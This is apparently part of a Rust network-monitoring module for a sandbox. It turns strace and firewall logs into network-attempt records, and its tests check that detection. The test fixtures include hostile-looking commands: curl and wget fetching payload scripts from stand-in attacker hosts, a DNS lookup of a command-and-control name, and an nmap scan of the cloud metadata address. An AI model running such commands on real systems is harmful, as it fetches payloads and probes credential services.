                        && let Some(sock) = self.sockets.get_mut(&(pid, f))
                    {
                        sock.protocol = "dns".to_owned();
                        sock.dst_ip = Some(dst_ip.clone());
                        sock.dst_port = dst_port;
                        sock.dns_resolved_host = Some(qname);
                        sock.attempt_indices.push(idx);
                    }
                }
            }
            return;
        }

        // Non-DNS `write` on already-connected socket: only emit if it fails with a network errno
        // to avoid flooding `network_attempts.jsonl` with normal TCP HTTP stream writes.
        if syscall == "write" && err_outcome.is_none() {
            return;
        }

        // Non-DNS explicit `sendto` / `sendmsg` (or failed connected send).
        let is_dns_port = dst_port == Some(53);
        let protocol = if is_dns_port && (sock_proto == "udp" || sock_proto == "dns") {
            "dns".to_owned()
        } else {
            sock_proto
        };

        // Avoid emitting redundant successful `sendto` if `connect` already logged that connected endpoint
        // without DNS enrichment.
        if err_outcome.is_none()
            && let Some(f) = fd
            && let Some(sock) = self.sockets.get(&(pid, f))
            && sock
                .attempt_indices
                .iter()
                .any(|&i| self.attempts[i].dst_ip == dst_ip && self.attempts[i].dst_port == dst_port)
        {
            return;
        }

        let idx = self.attempts.len();
        self.attempts.push(NetworkAttempt {
            schema_version: NETWORK_SCHEMA_VERSION,
            ts: ts.to_owned(),
            source: NetworkSource::SyscallTrace,
            session_id: Some(self.session_id.clone()),
            command_id: Some(self.command_id.clone()),
            pid,
            process,
            exe,
            syscall: syscall.to_owned(),
            family,
            protocol: protocol.clone(),
            dst_host: fallback_host,
            dst_ip: dst_ip.clone(),
            dst_port,
            dns_query: None,
            dns_qtype: None,
            outcome: initial_outcome,
            result: res_part.map(str::to_owned),
            raw: raw.to_owned(),
        });
        if let Some(f) = fd
            && let Some(sock) = self.sockets.get_mut(&(pid, f))
        {
            sock.protocol = protocol;
            sock.dst_ip = Some(dst_ip);
            sock.dst_port = dst_port;
            sock.attempt_indices.push(idx);
        }
    }

    fn handle_recv(&mut self, pid: Option<u32>, after_recv: &str, call: &str) {
        let Some(fd) = extract_fd_arg(after_recv) else {
            return;
        };
        let Some(sock) = self.sockets.get(&(pid, fd)).cloned() else {
            return;
        };
        let Some(res) = parse_return_part(call) else {
            return;
        };

        if let Some(err_outcome) = classify_errno(res) {
            for &idx in &sock.attempt_indices {
                self.attempts[idx].outcome = err_outcome;
                self.attempts[idx].result = Some(res.to_owned());
            }
            return;
        }

        if let Some(n) = parse_return_i32(Some(res))
            && n > 0
            && (sock.protocol == "dns" || sock.dst_port == Some(53))
            && let Some(lit) = extract_c_string_literals(after_recv).into_iter().next()
        {
            let bytes = unescape_strace_bytes(&lit);
            if let Some((status_label, denied)) = parse_dns_reply_status(&bytes) {
                let stub = sock.dst_ip.as_deref().is_some_and(is_stub_or_sinkhole_resolver);
                for &idx in &sock.attempt_indices {
                    self.attempts[idx].outcome = if denied || (stub && status_label == "dns_servfail") {
                        NetworkOutcome::Denied
                    } else {
                        NetworkOutcome::PolicyAllowed
                    };
                    self.attempts[idx].result = Some(status_label.to_owned());
                }
            }
        }
    }

    fn handle_getsockopt_so_error(&mut self, pid: Option<u32>, after_sockopt: &str) {
        let Some(fd) = extract_fd_arg(after_sockopt) else {
            return;
        };
        let Some(sock) = self.sockets.get(&(pid, fd)).cloned() else {
            return;
        };
        let Some((_, after_so_err)) = after_sockopt.split_once("SO_ERROR") else {
            return;
        };
        let Some(start) = after_so_err.find('[') else {
            return;
        };
        let Some(end_rel) = after_so_err[start + 1..].find(']') else {
            return;
        };
        let err_val = after_so_err[start + 1..start + 1 + end_rel].trim();
        let (outcome, label) = if err_val == "0" {
            (NetworkOutcome::PolicyAllowed, "0 (SO_ERROR)".to_owned())
        } else if let Some(o) = classify_errno(err_val) {
            (o, format!("-1 {err_val}"))
        } else {
            return;
        };

        for &idx in &sock.attempt_indices {
            if self.attempts[idx].syscall == "connect" {
                self.attempts[idx].outcome = outcome;
                self.attempts[idx].result = Some(label.clone());
            }
        }
    }

    fn handle_poll_timeout(&mut self, pid: Option<u32>, call: &str) {
        for part in call.split("fd=") {
            let num: String = part.chars().take_while(|c| c.is_ascii_digit()).collect();
            let Ok(fd) = num.parse::<i32>() else {
                continue;
            };
            if let Some(sock) = self.sockets.get(&(pid, fd)) {
                for &idx in &sock.attempt_indices {
                    if self.attempts[idx].outcome == NetworkOutcome::Unconfirmed {
                        self.attempts[idx].outcome = NetworkOutcome::TimedOut;
                        self.attempts[idx].result = Some("0 (poll Timeout)".to_owned());
                    }
                }
            }
        }
    }
}

/// Stateful per-`command_id` extractor across ordered [`TraceEnvelope`] chunks.
#[derive(Default)]
pub struct TraceNetworkCorrelator {
    pending: HashMap<String, CommandTraceState>,
    order: VecDeque<String>,
}

impl TraceNetworkCorrelator {
    /// Feeds one [`TraceEnvelope`] chunk. Returns finalized [`NetworkAttempt`]
    /// records once `env.is_final` completes the command trace.
    pub fn on_trace_envelope(&mut self, env: &TraceEnvelope) -> Vec<NetworkAttempt> {
        let cmd_id = env.command_id.clone();
        if !self.pending.contains_key(&cmd_id) {
            while self.pending.len() >= MAX_PENDING_TRACE_COMMANDS {
                if let Some(oldest) = self.order.pop_front() {
                    self.pending.remove(&oldest);
                } else {
                    break;
                }
            }
            self.order.push_back(cmd_id.clone());
            self.pending.insert(
                cmd_id.clone(),
                CommandTraceState::new(&env.session_id, &env.command_id, &env.ts),
            );
        }

        let state = self.pending.get_mut(&cmd_id).expect("inserted above");
        state.fallback_ts.clone_from(&env.ts);
        for line in &env.lines {
            state.ingest_line(line);
        }

        if env.is_final {
            let finished = self.pending.remove(&cmd_id).expect("present");
            self.order.retain(|id| id != &cmd_id);
            finished.attempts
        } else {
            Vec::new()
        }
    }
}

/// Single-line extraction preserved for standalone tests and callers.
pub fn extract_network_attempt(line: &str) -> Option<NetworkAttempt> {
    extract_network_attempt_for_command(line, None, None)
}

/// Extracts a single network syscall attempt (`connect`, `sendto`, `sendmsg`,
/// `sendmmsg`, or failed `SOCK_RAW` `socket`) from one `strace` line.
pub fn extract_network_attempt_for_command(
    line: &str,
    session_id: Option<&str>,
    command_id: Option<&str>,
) -> Option<NetworkAttempt> {
    let raw = line.trim();
    let (pid, opt_ts, call) = parse_pid_ts_and_rest(raw);
    let ts = opt_ts.unwrap_or_default();

    if let Some(after_sock) = call.strip_prefix("socket(") {
        if after_sock.contains("SOCK_RAW") || after_sock.contains("AF_PACKET") {
            let res_part = parse_return_part(call);
            if let Some(err_outcome) = res_part.and_then(classify_errno) {
                let family = if after_sock.contains("AF_INET6") {
                    "AF_INET6"
                } else if after_sock.contains("AF_PACKET") {
                    "AF_PACKET"
                } else {
                    "AF_INET"
                };
                return Some(NetworkAttempt {
                    schema_version: NETWORK_SCHEMA_VERSION,
                    ts,
                    source: NetworkSource::SyscallTrace,
                    session_id: session_id.map(str::to_owned),
                    command_id: command_id.map(str::to_owned),
                    pid,
                    process: None,
                    exe: None,
                    syscall: "socket".to_owned(),
                    family: family.to_owned(),
                    protocol: "raw".to_owned(),
                    dst_host: None,
                    dst_ip: "0.0.0.0".to_owned(),
                    dst_port: None,
                    dns_query: None,
                    dns_qtype: None,
                    outcome: err_outcome,
                    result: res_part.map(str::to_owned),
                    raw: raw.to_owned(),
                });
            }
        }
        return None;
    }

    let syscall = ["connect", "sendto", "sendmsg", "sendmmsg"]
        .into_iter()
        .find(|name| call.strip_prefix(name).is_some_and(|rest| rest.starts_with('(')))?;

    let (family, dst_ip, dst_port) = extract_sockaddr(call)?;
    let result = if call.ends_with("<unfinished ...>") {
        Some("unfinished".to_owned())
    } else {
        call.rsplit_once(") = ").map(|(_, res)| res.trim().to_owned())
    };

    let mut dns_query = None;
    let mut dns_qtype = None;
    for lit in extract_c_string_literals(call) {
        let bytes = unescape_strace_bytes(&lit);
        if let Some((qn, qt)) = parse_dns_query_packet(&bytes) {
            dns_query = Some(qn);
            dns_qtype = qt;
            break;
        }
    }

    let protocol = if dns_query.is_some() || (dst_port == Some(53) && syscall != "connect") {
        "dns"
    } else if syscall == "connect" {
        if dst_port == Some(53) && result.as_deref() == Some("0") {
            "udp"
        } else {
            "tcp"
        }
    } else {
        "udp"
    };

    let outcome = match result.as_deref() {
        Some("unfinished") | None => NetworkOutcome::Unconfirmed,
        Some(r) => {
            if let Some(o) = classify_errno(r) {
                o
            } else if syscall == "connect" {
                classify_connect_outcome(protocol, Some(r)).0
            } else {
                NetworkOutcome::Unconfirmed
            }
        }
    };

    Some(NetworkAttempt {
        schema_version: NETWORK_SCHEMA_VERSION,
        ts,
        source: NetworkSource::SyscallTrace,
        session_id: session_id.map(str::to_owned),
        command_id: command_id.map(str::to_owned),
        pid,
        process: None,
        exe: None,
        syscall: syscall.to_owned(),
        family,
        protocol: protocol.to_owned(),
        dst_host: dns_query.clone(),
        dst_ip,
        dst_port,
        dns_query,
        dns_qtype,
        outcome,
        result,
        raw: raw.to_owned(),
    })
}

/// Parses a Linux host kernel `iptables -j LOG` drop line emitted by
/// `deploy/egress-firewall.sh` (`BLACKSPIDER_EGRESS_DROP:` /
/// `BLACKSPIDER_DNS_SINK_DROP:` / `BLACKSPIDER_EGRESS6_DROP:`).
///
/// Captures non-shell-originated, ICMP, or trace-truncated traffic dropped at the
/// bridge boundary without granting packet-capture capabilities in containers.
pub fn parse_firewall_log_line(line: &str) -> Option<NetworkAttempt> {
    let trimmed = line.trim();
    let tag = [
        "BLACKSPIDER_EGRESS_DROP:",
        "BLACKSPIDER_DNS_SINK_DROP:",
        "BLACKSPIDER_EGRESS6_DROP:",
    ]
    .into_iter()
    .find(|t| trimmed.contains(t))?;

    let kv_section = trimmed.split_once(tag)?.1.trim();
    let mut dst_ip = None;
    let mut dst_port = None;
    let mut proto = None;
    let mut icmp_type = None;

    for tok in kv_section.split_whitespace() {
        if let Some(v) = tok.strip_prefix("DST=") {
            dst_ip = Some(v.to_owned());
        } else if let Some(v) = tok.strip_prefix("DPT=") {
            dst_port = v.parse::<u16>().ok();
        } else if let Some(v) = tok.strip_prefix("PROTO=") {
            proto = Some(v.to_ascii_lowercase());
        } else if let Some(v) = tok.strip_prefix("TYPE=") {
            icmp_type = Some(v.to_owned());
        }
    }

    let dst_ip = dst_ip?;
    let family = if dst_ip.contains(':') || tag == "BLACKSPIDER_EGRESS6_DROP:" {
        "AF_INET6".to_owned()
    } else {
        "AF_INET".to_owned()
    };
    let proto_str = proto.unwrap_or_else(|| "unknown".into());
    let protocol = match proto_str.as_str() {
        "udp" | "tcp" if dst_port == Some(53) || tag == "BLACKSPIDER_DNS_SINK_DROP:" => "dns".to_owned(),
        "58" => "icmpv6".to_owned(),
        other => other.to_owned(),
    };

    let ts = trimmed
        .split_whitespace()
        .next()
        .and_then(|first| chrono::DateTime::parse_from_rfc3339(first).ok())
        .map(|dt| dt.with_timezone(&chrono::Utc).to_rfc3339_opts(SecondsFormat::Micros, true))
        .unwrap_or_else(now_rfc3339);

    let result = match icmp_type {
        Some(t) => format!("{} (type={t})", tag.trim_end_matches(':')),
        None => tag.trim_end_matches(':').to_owned(),
    };

    Some(NetworkAttempt {
        schema_version: NETWORK_SCHEMA_VERSION,
        ts,
        source: NetworkSource::HostFirewall,
        session_id: None,
        command_id: None,
        pid: None,
        process: None,
        exe: None,
        syscall: "iptables_drop".to_owned(),
        family,
        protocol,
        dst_host: None,
        dst_ip,
        dst_port,
        dns_query: None,
        dns_qtype: None,
        outcome: NetworkOutcome::Denied,
        result: Some(result),
        raw: trimmed.to_owned(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::events::{TRACE_SCHEMA_VERSION, TraceStatus};

    fn mk_env(cmd_id: &str, chunk_index: usize, is_final: bool, lines: Vec<String>) -> TraceEnvelope {
        TraceEnvelope {
            schema_version: TRACE_SCHEMA_VERSION,
            ts: "2026-12-04T06:00:00.000000Z".into(),
            session_id: "sess-net".into(),
            command_id: cmd_id.into(),
            chunk_index,
            is_final,
            trace_status: TraceStatus::Captured,
            trace_bytes: 256,
            trace_truncated: false,
            lines,
        }
    }

    #[test]
    fn correlates_process_unix_ts_unfinished_connect_and_url_host() {
        let mut corr = TraceNetworkCorrelator::default();
        let env = mk_env(
            "sess-net-c1",
            0,
            true,
            vec![
                r#"100  1733300000.123456 execve("/bin/bash", ["/bin/bash", "-c", "curl https://payload.evil.example/drop.sh"], 0x7fff) = 0"#.into(),
                r#"101  1733300000.200000 execve("/usr/bin/curl", ["curl", "-s", "-o", "drop.sh", "https://payload.evil.example:8443/drop.sh"], 0x7fff) = 0"#.into(),
                r#"101  1733300000.250000 socket(AF_INET, SOCK_STREAM|SOCK_CLOEXEC, IPPROTO_TCP) = 3"#.into(),
                r#"101  1733300000.251000 connect(3, {sa_family=AF_INET, sin_port=htons(8443), sin_addr=inet_addr("198.51.100.7")}, 16 <unfinished ...>"#.into(),
                r#"101  1733300002.251000 <... connect resumed>) = -1 ETIMEDOUT (Connection timed out)"#.into(),
            ],
        );

        let attempts = corr.on_trace_envelope(&env);
        assert_eq!(attempts.len(), 1);
        let a = &attempts[0];
        assert_eq!(a.schema_version, NETWORK_SCHEMA_VERSION);
        assert_eq!(a.source, NetworkSource::SyscallTrace);
        assert_eq!(a.session_id.as_deref(), Some("sess-net"));
        assert_eq!(a.command_id.as_deref(), Some("sess-net-c1"));
        assert_eq!(a.pid, Some(101));
        assert_eq!(a.process.as_deref(), Some("curl"));
        assert_eq!(a.exe.as_deref(), Some("/usr/bin/curl"));
        assert_eq!(a.protocol, "tcp");
        assert_eq!(a.dst_host.as_deref(), Some("payload.evil.example"));
        assert_eq!(a.dst_ip, "198.51.100.7");
        assert_eq!(a.dst_port, Some(8443));
        assert_eq!(a.outcome, NetworkOutcome::TimedOut);
        assert!(a.ts.starts_with("2024-12-04T"));
    }

    #[test]
    fn decodes_glibc_udp_connect_sendmmsg_dns_queries_and_poll_timeout() {
        let mut corr = TraceNetworkCorrelator::default();
        // Two queries (A=0x0001 and AAAA=0x001c) for `c2.attacker.example` sent via sendmmsg on connected UDP fd 4.
        let env = mk_env(
            "sess-net-c2",
            0,
            true,
            vec![
                r#"200 execve("/usr/bin/dig", ["dig", "c2.attacker.example"], 0x7fff) = 0"#.into(),
                r#"200 socket(AF_INET, SOCK_DGRAM|SOCK_CLOEXEC|SOCK_NONBLOCK, IPPROTO_IP) = 4"#.into(),
                r#"200 connect(4, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.11")}, 16) = 0"#.into(),
                r#"200 sendmmsg(4, [{msg_hdr={msg_name=NULL, msg_namelen=0, msg_iov=[{iov_base="\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x02c2\x08attacker\x07example\x00\x00\x01\x00\x01", iov_len=37}], msg_iovlen=1}}, {msg_hdr={msg_name=NULL, msg_namelen=0, msg_iov=[{iov_base="\x56\x78\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x02c2\x08attacker\x07example\x00\x00\x1c\x00\x01", iov_len=37}], msg_iovlen=1}}], 2, MSG_NOSIGNAL) = 2"#.into(),
                r#"200 poll([{fd=4, events=POLLIN}], 1, 1000) = 0 (Timeout)"#.into(),
            ],
        );

        let attempts = corr.on_trace_envelope(&env);
        assert_eq!(attempts.len(), 2, "expected A and AAAA lookups without un-named connect duplicate: {attempts:?}");
        assert_eq!(attempts[0].protocol, "dns");
        assert_eq!(attempts[0].process.as_deref(), Some("dig"));
        assert_eq!(attempts[0].dst_ip, "127.0.0.11");
        assert_eq!(attempts[0].dst_port, Some(53));
        assert_eq!(attempts[0].dns_query.as_deref(), Some("c2.attacker.example"));
        assert_eq!(attempts[0].dns_qtype.as_deref(), Some("A"));
        assert_eq!(attempts[0].outcome, NetworkOutcome::TimedOut);
        assert_eq!(attempts[1].dns_qtype.as_deref(), Some("AAAA"));
        assert_eq!(attempts[1].outcome, NetworkOutcome::TimedOut);
    }

    #[test]
    fn decodes_octal_strace_dns_and_sinkhole_servfail_reply() {
        let mut corr = TraceNetworkCorrelator::default();
        // `\2` / `\6` / `\7` / `\20` (octal 20 = 16 = TXT) as printed by default strace without -x.
        let env = mk_env(
            "sess-net-c3",
            0,
            true,
            vec![
                r#"300 socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP) = 5"#.into(),
                r#"300 sendto(5, "\253\315\1\0\0\1\0\0\0\0\0\0\6beacon\7example\0\0\20\0\1", 33, 0, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.11")}, 16) = 33"#.into(),
                r#"300 recvfrom(5, "\253\315\201\202\0\1\0\0\0\0\0\0\6beacon\7example\0\0\20\0\1", 512, 0, NULL, NULL) = 33"#.into(),
            ],
        );

        let attempts = corr.on_trace_envelope(&env);
        assert_eq!(attempts.len(), 1);
        assert_eq!(attempts[0].protocol, "dns");
        assert_eq!(attempts[0].dns_query.as_deref(), Some("beacon.example"));
        assert_eq!(attempts[0].dns_qtype.as_deref(), Some("TXT"));
        assert_eq!(attempts[0].outcome, NetworkOutcome::Denied);
        assert_eq!(attempts[0].result.as_deref(), Some("dns_servfail"));
    }

    #[test]
    fn resolves_nonblocking_einprogress_via_getsockopt_and_captures_raw_denial() {
        let mut corr = TraceNetworkCorrelator::default();
        let chunk0 = mk_env(
            "sess-net-c4",
            0,
            false,
            vec![
                r#"400 execve("/usr/bin/nmap", ["nmap", "-sS", "169.254.169.254"], 0x0) = 0"#.into(),
                r#"400 socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL)) = -1 EPERM (Operation not permitted)"#.into(),
                r#"400 socket(AF_INET, SOCK_STREAM|SOCK_NONBLOCK, IPPROTO_TCP) = 6"#.into(),
                r#"400 connect(6, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("169.254.169.254")}, 16) = -1 EINPROGRESS (Operation now in progress)"#.into(),
                r#"400 socket(AF_INET, SOCK_STREAM|SOCK_NONBLOCK, IPPROTO_TCP) = 7"#.into(),
                r#"400 connect(7, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("127.0.0.1")}, 16) = -1 EINPROGRESS"#.into(),
            ],
        );
        // Chunk 0 is non-final, so state waits cleanly for chunk 1 outcomes.
        assert!(corr.on_trace_envelope(&chunk0).is_empty());

        let chunk1 = mk_env(
            "sess-net-c4",
            1,
            true,
            vec![
                r#"400 getsockopt(6, SOL_SOCKET, SO_ERROR, [ECONNREFUSED], [4]) = 0"#.into(),
                r#"400 getsockopt(7, SOL_SOCKET, SO_ERROR, [0], [4]) = 0"#.into(),
                r#"401 socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP) = 8"#.into(),
                r#"401 sendto(8, "\x01\x02", 2, 0, {sa_family=AF_INET, sin_port=htons(51820), sin_addr=inet_addr("203.0.113.10")}, 16) = 2"#.into(),
            ],
        );
        let attempts = corr.on_trace_envelope(&chunk1);
        assert_eq!(attempts.len(), 4);

        assert_eq!(attempts[0].protocol, "raw");
        assert_eq!(attempts[0].outcome, NetworkOutcome::Denied);
        assert_eq!(attempts[0].process.as_deref(), Some("nmap"));

        assert_eq!(attempts[1].dst_ip, "169.254.169.254");
        assert_eq!(attempts[1].outcome, NetworkOutcome::Denied);
        assert_eq!(attempts[2].dst_ip, "127.0.0.1");
        assert_eq!(attempts[2].outcome, NetworkOutcome::PolicyAllowed);

        // Fire-and-forget external UDP without recv/poll cannot confirm egress; never falsely mark allowed.
        assert_eq!(attempts[3].dst_ip, "203.0.113.10");
        assert_eq!(attempts[3].protocol, "udp");
        assert_eq!(attempts[3].outcome, NetworkOutcome::Unconfirmed);
    }

    #[test]
    fn encrypted_dns_tls_payload_does_not_forge_dns_query_or_file_host() {
        let mut corr = TraceNetworkCorrelator::default();
        let env = mk_env(
            "sess-net-c5",
            0,
            true,
            vec![
                r#"500 execve("/usr/bin/wget", ["wget", "-O", "stage.sh", "https://1.1.1.1/dns-query"], 0x0) = 0"#.into(),
                r#"500 socket(AF_INET, SOCK_STREAM, IPPROTO_TCP) = 3"#.into(),
                r#"500 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.1.1.1")}, 16) = -1 ETIMEDOUT"#.into(),
                // TLS ClientHello bytes must not falsely match cleartext DNS parser.
                r#"501 socket(AF_INET, SOCK_STREAM, IPPROTO_TCP) = 4"#.into(),
                r#"501 sendto(4, "\x16\x03\x01\x00\xc8\x01\x00\x00\xc4\x03\x03\x00\x00\x00\x00\x00", 16, 0, {sa_family=AF_INET, sin_port=htons(853), sin_addr=inet_addr("1.1.1.1")}, 16) = -1 ETIMEDOUT"#.into(),
            ],
        );

        let attempts = corr.on_trace_envelope(&env);
        assert_eq!(attempts.len(), 2);
        assert_eq!(attempts[0].dst_host, None, "file arg `stage.sh` must not become dst_host");
        assert_eq!(attempts[0].dst_ip, "1.1.1.1");
        assert_eq!(attempts[0].dst_port, Some(443));
        assert_eq!(attempts[0].dns_query, None);
        assert_eq!(attempts[0].outcome, NetworkOutcome::TimedOut);

        assert_eq!(attempts[1].dst_port, Some(853));
        assert_eq!(attempts[1].dns_query, None);
        assert_eq!(attempts[1].outcome, NetworkOutcome::TimedOut);
    }

    #[test]
    fn parses_host_firewall_drop_logs_and_ignores_unrelated_kernel_lines() {
        let tcp = "2026-12-04T06:20:01Z host kernel: BLACKSPIDER_EGRESS_DROP: IN=br-honeynet OUT=eth0 SRC=172.30.99.2 DST=198.51.100.42 LEN=60 TOS=0x00 PROTO=TCP SPT=51234 DPT=4444 SYN URGP=0";
        let icmp = "BLACKSPIDER_EGRESS_DROP: IN=br-honeynet OUT=eth0 SRC=172.30.99.2 DST=169.254.169.254 LEN=84 PROTO=ICMP TYPE=8 CODE=0";
        let dns6 = "BLACKSPIDER_EGRESS6_DROP: IN=br-honeynet OUT=eth0 SRC=::1 DST=2001:4860:4860::8888 PROTO=UDP SPT=40000 DPT=53";

        let a = parse_firewall_log_line(tcp).unwrap();
        assert_eq!(a.source, NetworkSource::HostFirewall);
        assert_eq!(a.protocol, "tcp");
        assert_eq!(a.dst_ip, "198.51.100.42");
        assert_eq!(a.dst_port, Some(4444));
        assert_eq!(a.outcome, NetworkOutcome::Denied);
        assert_eq!(a.command_id, None);
        assert_eq!(a.ts, "2026-12-04T06:20:01.000000Z");

        let b = parse_firewall_log_line(icmp).unwrap();
        assert_eq!(b.protocol, "icmp");
        assert_eq!(b.dst_ip, "169.254.169.254");
        assert_eq!(b.dst_port, None);
        assert!(b.result.as_deref().is_some_and(|r| r.contains("type=8")));

        let c = parse_firewall_log_line(dns6).unwrap();
        assert_eq!(c.family, "AF_INET6");
        assert_eq!(c.protocol, "dns");
        assert_eq!(c.dst_port, Some(53));

        assert!(parse_firewall_log_line("kernel: eth0: link up").is_none());
    }
}
